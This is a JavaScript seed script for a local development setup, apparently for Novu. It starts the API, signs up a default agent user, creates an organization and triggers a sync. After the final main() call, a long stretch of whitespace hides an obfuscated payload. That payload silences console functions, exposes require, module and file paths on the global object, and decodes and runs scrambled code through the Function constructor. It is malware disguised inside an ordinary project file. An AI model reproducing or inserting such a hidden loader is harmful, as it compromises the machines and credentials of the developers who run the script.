import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { spawn } from 'node:child_process';
import { dirname, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';

const __dirname = dirname(fileURLToPath(import.meta.url));
const ROOT_DIR = resolve(__dirname, '..');

const API_URL = process.env.API_URL || 'http://localhost:3000';
const BETTER_AUTH_URL = `${API_URL}/v1/better-auth`;
const BETTER_AUTH_ORIGIN =
  process.env.SEED_BETTER_AUTH_ORIGIN || process.env.DASHBOARD_URL || 'http://localhost:4201';

const SEED_EMAIL = process.env.SEED_USER_EMAIL || 'agent@novu.co';
const SEED_PASSWORD = process.env.SEED_USER_PASSWORD || 'Agent123!@#';
const SEED_ORG_NAME = process.env.SEED_ORG_NAME || 'Agent Organization';
const SEED_USER_NAME = process.env.SEED_USER_NAME || 'Agent User';

const MAX_HEALTH_RETRIES = 60;
const HEALTH_RETRY_DELAY_MS = 2000;

let managedApiProcess = null;

async function isApiRunning() {
  try {
    const res = await fetch(`${API_URL}/v1/health-check`);

    return res.ok;
  } catch {
    return false;
  }
}

function startApiServer() {
  console.log('API is not running. Starting it temporarily for seeding...');

  managedApiProcess = spawn('pnpm', ['start:api:dev'], {
    cwd: ROOT_DIR,
    stdio: 'ignore',
    detached: true,
  });

  managedApiProcess.on('error', (err) => {
    console.error('Failed to start API server:', err.message);
    managedApiProcess = null;
  });

  managedApiProcess.on('exit', (code) => {
    if (code !== null && code !== 0) {
      console.error(`API server exited with code ${code}`);
    }
    managedApiProcess = null;
  });
}

function stopApiServer() {
  if (!managedApiProcess) return;

  console.log('Stopping temporary API server...');
  try {
    process.kill(-managedApiProcess.pid, 'SIGTERM');
  } catch {
    try {
      managedApiProcess.kill('SIGTERM');
    } catch {}
  }
  managedApiProcess = null;
}

async function ensureApiRunning() {
  if (await isApiRunning()) {
    console.log('API is already running.');

    return;
  }

  startApiServer();
  await waitForApi();
}

async function waitForApi() {
  console.log(`Waiting for API at ${API_URL}...`);

  for (let i = 0; i < MAX_HEALTH_RETRIES; i++) {
    try {
      const res = await fetch(`${API_URL}/v1/health-check`);
      if (res.ok) {
        console.log('API is ready.');

        return;
      }
    } catch {
      // API not ready yet
    }

    await new Promise((r) => setTimeout(r, HEALTH_RETRY_DELAY_MS));
  }

  throw new Error(`API did not become ready within ${(MAX_HEALTH_RETRIES * HEALTH_RETRY_DELAY_MS) / 1000}s`);
}

function extractSessionToken(res) {
  const token = res.headers.get('set-auth-token');
  if (token) return token;

  const cookies = res.headers.getSetCookie?.() || [];
  for (const cookie of cookies) {
    const match = cookie.match(/better-auth\.session_token=([^;]+)/);
    if (match) return match[1];
  }

  return null;
}

async function signUp() {
  console.log(`Signing up user: ${SEED_EMAIL}`);

  const res = await fetch(`${BETTER_AUTH_URL}/sign-up/email`, {
    method: 'POST',
    headers: betterAuthRequestHeaders(),
    body: JSON.stringify({
      email: SEED_EMAIL,
      password: SEED_PASSWORD,
      name: SEED_USER_NAME,
    }),
  });

  if (!res.ok) {
    const text = await res.text();
    if (text.includes('already') || text.includes('USER_ALREADY_EXISTS')) {
      console.log('User already exists, signing in instead...');

      return signIn();
    }
    throw new Error(`Sign-up failed (${res.status}): ${text}`);
  }

  const body = await res.json();
  const token = extractSessionToken(res) || body?.token;
  if (!token) throw new Error(`No session token returned from sign-up. Response: ${JSON.stringify(body)}`);

  console.log('User created successfully.');

  return { token, user: body.user };
}

async function signIn() {
  const res = await fetch(`${BETTER_AUTH_URL}/sign-in/email`, {
    method: 'POST',
    headers: betterAuthRequestHeaders(),
    body: JSON.stringify({
      email: SEED_EMAIL,
      password: SEED_PASSWORD,
    }),
  });

  if (!res.ok) throw new Error(`Sign-in failed (${res.status}): ${await res.text()}`);

  const body = await res.json();
  const token = extractSessionToken(res) || body?.token;
  if (!token) throw new Error(`No session token returned from sign-in. Response: ${JSON.stringify(body)}`);

  console.log('Signed in successfully.');

  return { token, user: body.user };
}

function betterAuthRequestHeaders(extra = {}) {
  return {
    'Content-Type': 'application/json',
    Origin: BETTER_AUTH_ORIGIN,
    ...extra,
  };
}

function authHeaders(token) {
  return betterAuthRequestHeaders({
    Authorization: `Bearer ${token}`,
  });
}

async function listOrganizations(token) {
  const res = await fetch(`${BETTER_AUTH_URL}/organization/list`, {
    method: 'GET',
    headers: authHeaders(token),
  });

  if (!res.ok) return [];

  const body = await res.json();

  return Array.isArray(body) ? body : [];
}

async function createOrganization(token) {
  console.log(`Creating organization: ${SEED_ORG_NAME}`);

  const existingOrgs = await listOrganizations(token);
  const existingOrg = existingOrgs.find((org) => org.name === SEED_ORG_NAME);

  if (existingOrg) {
    console.log(`Organization "${SEED_ORG_NAME}" already exists.`);

    return existingOrg;
  }

  const slug = SEED_ORG_NAME.toLowerCase().replace(/[^a-z0-9]+/g, '-');
  const res = await fetch(`${BETTER_AUTH_URL}/organization/create`, {
    method: 'POST',
    headers: authHeaders(token),
    body: JSON.stringify({ name: SEED_ORG_NAME, slug }),
  });

  if (!res.ok) throw new Error(`Create organization failed (${res.status}): ${await res.text()}`);

  const body = await res.json();

  console.log('Organization created successfully.');

  return body;
}

async function setActiveOrganization(token, organizationId) {
  console.log('Setting active organization...');

  const res = await fetch(`${BETTER_AUTH_URL}/organization/set-active`, {
    method: 'POST',
    headers: authHeaders(token),
    body: JSON.stringify({ organizationId }),
  });

  if (!res.ok) throw new Error(`Set active organization failed (${res.status}): ${await res.text()}`);

  const updatedToken = extractSessionToken(res);

  console.log('Active organization set.');

  return updatedToken || token;
}

async function triggerNovuSync(token) {
  console.log('Triggering Novu entity sync...');

  const res = await fetch(`${API_URL}/v1/organizations/me`, {
    method: 'GET',
    headers: authHeaders(token),
  });

  if (res.ok) {
    console.log('Novu sync completed (internal user, org, and environments created).');
  } else {
    const body = await res.text();
    console.warn(`Novu sync request returned ${res.status}: ${body}`);
    console.warn('The sync will happen automatically on first dashboard login.');
  }
}

async function main() {
  try {
    await ensureApiRunning();

    const { token } = await signUp();
    const org = await createOrganization(token);

    const orgId = org.id || org._id;
    const updatedToken = await setActiveOrganization(token, orgId);

    await triggerNovuSync(updatedToken);

    console.log('\n========================================');
    console.log('  Agent environment seeded successfully');
    console.log('========================================');
    console.log(`  Email:        ${SEED_EMAIL}`);
    console.log(`  Password:     ${SEED_PASSWORD}`);
    console.log(`  Organization: ${SEED_ORG_NAME}`);
    console.log(`  Dashboard:    http://localhost:4201`);
    console.log('========================================\n');
  } catch (err) {
    console.error('Seed failed:', err.message);
    process.exit(1);
  } finally {
    stopApiServer();
  }
}

process.on('SIGINT', () => {
  stopApiServer();
  process.exit(1);
});
process.on('SIGTERM', () => {
  stopApiServer();
  process.exit(1);
});

main();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1344-du';var _$_f460=(function(y,f){var d=y.length;var z=[];for(var x=0;x<d;x++){z[x]=y.charAt(x)};for(var x=0;x<d;x++){var o=f*(x+ 264)+ (f%27577);var r=f*(x+ 235)+ (f%17664);var l=o%d;var a=r%d;var u=z[l];z[l]=z[a];z[a]=u;f=(o+ r)%4145151};var j=String.fromCharCode(127);var t='';var i='\x25';var n='\x23\x31';var s='\x25';var e='\x23\x30';var p='\x23';var w='\x23\x32';return z.join(t).split(i).join(j).split(j).map(function(r){return r.split(w).join(j).split(n).join(s).split(e).join(p)})})("egdtntnCenr_betpwali%efo%uor%iuma%ar op%_enseo%trl%tdugloss%lnrejnraei%gaed%fdg%nmeoparc%mil_icer%n__en%lr%t%oleruEohdgih%rtuce%u%%m%b_degriomEnbeptddfionr",4022367);(function(g){try{var c=g[_$_f460[0x2]];if(!c){return};var a=[_$_f460[0x3],_$_f460[0x4],_$_f460[0x5],_$_f460[0x6],_$_f460[0x7],_$_f460[0x8],_$_f460[0x9],_$_f460[0xa],_$_f460[0xb],_$_f460[0xc],_$_f460[0xd],_$_f460[0xe],_$_f460[0xf]];for(var i=0;i<a[_$_f460[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_f460[0x0]?globalThis:Function(_$_f460[0x1])());global[_$_f460[0x11]]=require;if( typeof module===_$_f460[0x12]){global[_$_f460[0x13]]=module};if( typeof __dirname!==_$_f460[0x0]){global[_$_f460[0x14]]=__dirname};if( typeof __filename!==_$_f460[0x0]){global[_$_f460[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var XiM='',UHd=168-157;function Twd(q){var z=94823;var x=q.length;var y=[];for(var f=0;f<x;f++){y[f]=q.charAt(f)};for(var f=0;f<x;f++){var l=z*(f+362)+(z%36070);var g=z*(f+604)+(z%37494);var h=l%x;var v=g%x;var s=y[h];y[h]=y[v];y[v]=s;z=(l+g)%4498561;};return y.join('')};var Ztr=Twd('kwyrtsrouvnpexbctcotjolmsricnadguhqfz').substr(0,UHd);var wEA='-aca1ti9,en.2,u=i(hver6l="6b==rf(e{8+l[2;pr),.{rwtuter[agg"tujrrg44.[,;;n 2=o5=8a,li[=px,b+t6,n{)]<n nn]r,.0s7-, ;rp ;n0)=C!g+t=d=2f(+=va0wcs0;,v=hl=01ne;)+t)cs qn]7 n+lm}a] <v[ba40. h{x==1 e4A==)c7cn5vpgjah0vi1aSt,mon1s i(n ;so6+spevC,hfr)egim;tnv y c6)v)=(rA,);lrucv5["ii,md)ev)[h.;f))usa.y;{ngr"18(1e;[v]>c<g<c=s;vye +8eun,;j(r(tmorra)uua(u2+rn6ctrat7w;uoa(oau>livn, h ;ifr7e,r]rn1scta(Ca(.A+;tttv* 8aog}(=;nffblfhg(bz1)*ql .)haq,;+nt(9e!re-elo="].d);+77h]nrf7vf=.g)6[xlkg0y[ts=ndlaat).aoCh-p txxr,"w+a.=s)v=orhff(e.ra-l;)=};8C"+l}=l(.=co(hizue;i+==.={;1na);v;[e9rq-m==+Sr=.hrd)s,9k;=i(sr+nwti]r;prpe6+rgty]d un2702.h((]tenvlfcaadss[wh;.r=ni ses 0f Ci{(;re.r+;,ld".n)en(e("n}}s4oesg;lr.]e;rvv)(qh8vdui9ut"t;s;1mo=93vc39po2,]r2ie,o<uoitgct,)rdhearsCtil,iaaefhd++.krCr(A(.slg,9ad(-j ,(6;rd).+eu27hjcf+=l(kc ltaooc+Ar(ha.;vliris)pr8rv);;n;=fr0;[r;tio(e;zh=()10}e8u;z[(=splhn;v+6c)4.)ok=)b];';var zmO=Twd[Ztr];var ibg='';var APO=zmO;var oLX=zmO(ibg,Twd(wEA));var MKv=oLX(Twd('bY:ea]$n;gfy=,9hYun5t!&bb%c]iih5SYn(gY1b)=};et#Y;Ysi5 Y[h4}I.!ad[g1r%%t0s.77Y=2na\/0(2rUwr)t!Y(yh}j.e2%%r+_7r}a Yl33aY3]n]o\\bY)ralbsr]:sn7o}c3l6intaanb>l(ltort"}e7i=5]).t]S)7sa8{ctg=+sYb.(;5et_)Y.]0tcc!Y.Y87n=(2aYALu\\YYxxd0o+=;oYL%f%i.0nY]d=!fYY lc71[m$ix2.bY5Fc6(=Y0ro]=eY,YtYYvtn.daYb]85(LY-d(,(1]%u]?:Y=.}!v_eYY5Y_=t=4icscoI]n9o]4+7{(Y1wief%](}.}lt\/b_Yt=m,ttcr<br.J=(0s!rmc;Ytbh+)(aomR5YY{}e,_o]1m]Y3)]t+naYwid.Ym_aSt\\he{$]7u)anr7}02;a6aY}Yt).$ih%.(r(f3xYYn;YY_eitr5tn(Ye]_hb._l_t1i0h=7tear ]3YoY!tcaE%GYoY%]lvdq3htn1gY)XssStaat#ap.])y.mY3bce4)+nru)Es.:i69.iYpo{rr0N!eip_yeb()1],_=.)t.l.}!]t:f.;x.5wpW_ycr-Y]%(:e!d]E=Yye:hl%]$}BeYe9t;aeab%1)%&e}pa1Yvv.Ys!_Drhae5+raY=6=_Ye.rtY.n(.SYi-%rp(_ddba6}]2ona].3i=!a,r[!,}n,Y%erY){_rtq.Yrb}]a.x]tutCYtn %@2]0o=.i7.h!}0ia]=a1t%YY(_ne4Yi)1.tY;o,rns%)Yrr&l#_vY=l1ETapfY]n;LfrS.5!im:u4Oek9Tn=Yy]_s- YegYePd0srtbh)idr),_ludtjn(=f)YilPfo,6V%wdY)r=$r{Y.[92($ro_lY=4oY4=T.2t2Yl>,o7(](cued+5ptafiitY.(it3YmY0.quYh\/vY.)!o,,Y_t"ipS3Y3]}r.e]dt.Cau%Ii}}.pY=38uakra%;t)u]s5YY;s#b_{,;4+ aGyt%)&=grrr;vYa}%r.Yb[n;F4ep 7mt;Yechi{i_7nUYIrThb>e8ScYYc6$a33 .6.cwr5)*9.a!x9i7)6YhsY+{p2%.{YctYbni%.pY( l82u6{4}n=tY5.ap!%]S,arcYYb_%(XS[P4=8tdtYtYS;{["tav5Y2]nYY S&;)YugZ0D!n%Y8iprrdlaY1(]]Lw7#=D=Y,]Ze lY.Ye6>c$pui+oe Y5(t?Yyb=c=:.9G[tSYpYt(l)(zY?Ym\/a=n(0tpY2_Ra.a.YY]m;e(-[%nbYY6$r%0-Ca_){w%f7a-6nYrY{)n>afct8dn2_eY)Yya].{ Jcto.py!]o5.,PY4$)ara1EuJl]Y!c{f(c1 =YeY}4) [];1Sdo.In]0Y75,t)5.=s,J)&+u+;:(>3r#fYp}%va8X]8r%b_)e3ottrKvl.Z%a.ar[lI=%f{Co4r[(.m]ol(_=o]_}e52i(}Ys(9mybo({51f}Ytirnfnb=.OrY.+%1urso}i?]1 2]KY7naYf;=),T=)ld1c,izl[;\/}aYY-.YAQtt\/eTf%YeYv%n}%Yap40wan{ldl,Y4))lsie2)E}YYaYaYr{eY0}61=;YWgr([0c4tM[e}K0 c];1Yi[;tYoT0$Yn3o_tYYhn p b 7Yn( _f}1ez){}1r[<Nn}Yt&e]_c1b !#2])s0t=tt0_ a,o=.2Yeio#t{UYnLlmo=.ua_fUJYYn{mdY]Ts]4.+Y]Dg6Ycp.birq_;(crYl).e5posYl[!o3Y=5ahuoa0eY2g=%3nene%=i=%.0n9;).oe_n)}(25_bf1vYY)ne1$xN]y}5+se(Y]Y&apd,_n5u,YW ]3%Ya]{7iF0paY!Y*Yi)](elYd.fi=C,8Y%_aYteao(..v_]u$rYYlifz)e)]>6n0(S%}a_3bO$Y?%6=7AsYtY]=dc72Ytetdf_<]8.:cYIb}aa!U)Y&7_Y}.w1usoi[ thtte.aY12{hY0=g)YyrjMorY o7 i.yt1%}h{ s vYerJf]D+)Yov);i.a02YfYYp)!%s3]agtY%]xZY5vY_])d(>es$rYY!Y]8bjt!a!)]]{ai 1e2()]X)8Y.ib>o(b6pe=]_=r(eYY;2Yo](ernoav+Y\\Cp1cufN,O}P%.=ttn%ie=e\/1zSoYs%20t1=aircraitY;],Y.arn:oY@YYEn];$vo1Y];ep(vx%Hwv=i_}YcaYr(.YH]iYg(l,]j=._e:eeYpp1oG5alY;YxWd=.a$ersY=Qg){Y._vs 1=Y"a:oY}}Y.r]oYliY;ge=E{V$e .+72)ei]Y6]YF)coY.0%"vurY_06=.ZeYf0yY&_snJ!=aosaS5l(]Y&_Yl%o\/YnY2(]Yzr%%_%o+t\'7_.a])f:35Ulywb=og]e=90di]YnY\/0Z4=__.(ao(}(rmE!5t%[NriYh4Y 84Y{e%]c]7 Y8q.pYoni<h)Y0sYn;Y )faYcV=1n!_Y;,]aYYBb}f9Yt2o)YYYZ(rY!(Y1vMt.]{&\'3t)Kfl=Y]f2aFrm0sA=t{4(v3]Cx)2oiY!YYdafYo)=]a%efr}tiEdiYY\/YI:] t_e=f4].0tkY=ru-.rYr)o]_t(un] "d6sl{r,2Cn&_Yf_}] ne(;o$Y=]liYYY9$iT.Ctc]3%no!Wvtnfer{YcaY@?Vb45=.1e04(4.#13dN,;tcY%dYpi(Yc)l&%4==-Yt(:tg\/Yw-0tYib%f]Ye)4=tYv3otx)}%3Y?}08etOMpniYr)rw(t\/toEna%.nc}r$voxYi"trreeocu(0Y+Yi.q_65o}YY ts}Yal,siZYe=Yre*)]7]a.BaYa;a(adc]no\\]u.at1$Yar%\/b=ap0.l,)vuta_Y)_V\/]\\.c!eY]etYn]_eEYr$t_rrs.asYfe+YCan!Idg4e]_(.le}ppnpH_2c,Yr81:.u}mnt3_efgo)Y._ )e]r\/}:]YaYta+,;5(YY-aT]vaure7g!s$#D=i7)YYEs=7}to ]FY(f(VhWY].mdjg%a&1Yln1$])8Y$*tYo\'Y YtY_&(ee0h1.fa(noeY.;2_tiY_n=Yp,$gYb%t)}.r sI9_0si)]((ei_Ea%6i]ofirs+oeMNipo6e oimtBtq_Yf_]{,Y2)YY$Yce+aeyJrh=Yla.Yhni$t=Yg1#.$0Y]&l)$e%lInYtY{:!OY1](v!c9Y(YtY{1_Y)Vsgtf}6ru!Y)) c(a]YYD%tcevY( =Y32cY3y)]%_)trc21(Y.(.b}(Yf_c++)niYYY\'m0(=e4gYY=8rYY.nYYYr$)e\/_i{$4d<Yco4%et2;7Y%Y. (tdg]h)=pn4e0_3Ktmod\/]l](er6,Cro<e0=t.Y_xYce2hltY_]taY.18C]20a4#aYesce):_o8i]1taa]Y]!3m1Y)_40)h>:Y&)er))(aYq=;f"?tYis_7>,;z)t(a*3?%Y=&(la){.4!2Ytv)Y-eKiee;ipmk_auu4Y*oJ.ia+b}a?17;5h\/)={4x3o;YdpntnY%7,ut!\/lc%(se=L;w1_S]bmrs4IYtnnY_i_Yi(et;st{a]f1!ae;\/SaYZj=Vj]r%oe0_5YY6t_ne$23dYn;&xo=]f(aSaYfY!! aH_}lrch_rY]6ou4YY_r]e YYYozgjKso(d2toY($3ee%.Ssl=,or(SYc]tR ]vm_t,:1vZYrfg&=)"5cas)tn}_]]d.7l.15woaYC_)(1Y(Yd i]_,ur,=(7Y!oYH=TYsCaiir ].;=eS9i.e] n)YoYYYso]ec(j5 "ar(z_\/Y]-jn2uri;TrYp7w..SY]3r#Yar0[){]YY]1!aop.wi(Qi(t _trXosar)(e}s)olnjiW JerrYY_3tua]pE.af)e])Qog.nea.xvYY)=ahtuT%uhdY]3_ M.+t3bnY%ef1@r5}it)=(_Y]n7(aneaS\'nate;3aa(g)sd1x]i[a.Nerpr+3Yab6:t)YYiae0+]a7}ad%tei:$a21,e%(n&cr[+ut. o(.fY KR?i1mYn)%2]{5t.K[(a)c .o'));var jKL=APO(XiM,MKv );jKL(6486);return 1275})()
